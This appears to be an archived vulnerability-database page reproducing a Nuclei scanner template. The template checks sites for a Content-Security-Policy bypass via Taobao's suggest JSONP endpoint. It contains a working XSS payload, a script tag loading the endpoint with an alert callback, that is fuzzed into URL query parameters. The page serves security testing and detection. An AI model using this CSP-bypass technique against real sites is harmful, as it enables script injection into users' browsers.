---
title: 'taobao-suggest-csp-bypass: Content-Security-Policy Bypass - Taobao Suggest'
cve: ''
severity: 中危
type: ''
vendor: ''
product: taobao-suggest
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/taobao-suggest-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cxzbPIZct7q0VxuPcHArxsy2UfZVeMXmY33e3nq8HIeb1uCaADL7wCuPA7TPMajmUmUBgk3U7rcBtDZxgwPORKgxWcUmvIPLi_QU0RXG6wHwFWxGf9iGOQ
references:
- https://s4e.io/tools/taobao-suggest-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
---

# taobao-suggest-csp-bypass: Content-Security-Policy Bypass - Taobao Suggest

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cxzbPIZct7q0VxuPcHArxsy2UfZVeMXmY33e3nq8HIeb1uCaADL7wCuPA7TPMajmUmUBgk3U7rcBtDZxgwPORKgxWcUmvIPLi_QU0RXG6wHwFWxGf9iGOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：taobao-suggest
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: taobao-suggest-csp-bypass

info:
  name: Content-Security-Policy Bypass - Taobao Suggest
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,taobao-suggest,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "taobao.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: taobao_suggest_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://suggest.taobao.com/sug?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "taobao_suggest_csp_xss == true"
# digest: 4b0a00483046022100bb28bd9183776bbbc499fd570c46f5a196b8c21d58b23825c79c9c43e90498a4022100f0030f60870194ac9324a190b641a97a7f81d127f59bddaf050ea218332a79d8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_taobao-suggest-csp-bypass-content-security-policy-bypass-taobao-suggest.yaml`](../../pocs/2025/2025_taobao-suggest-csp-bypass-content-security-policy-bypass-taobao-suggest.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/taobao-suggest-csp-bypass.yaml
- https://s4e.io/tools/taobao-suggest-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
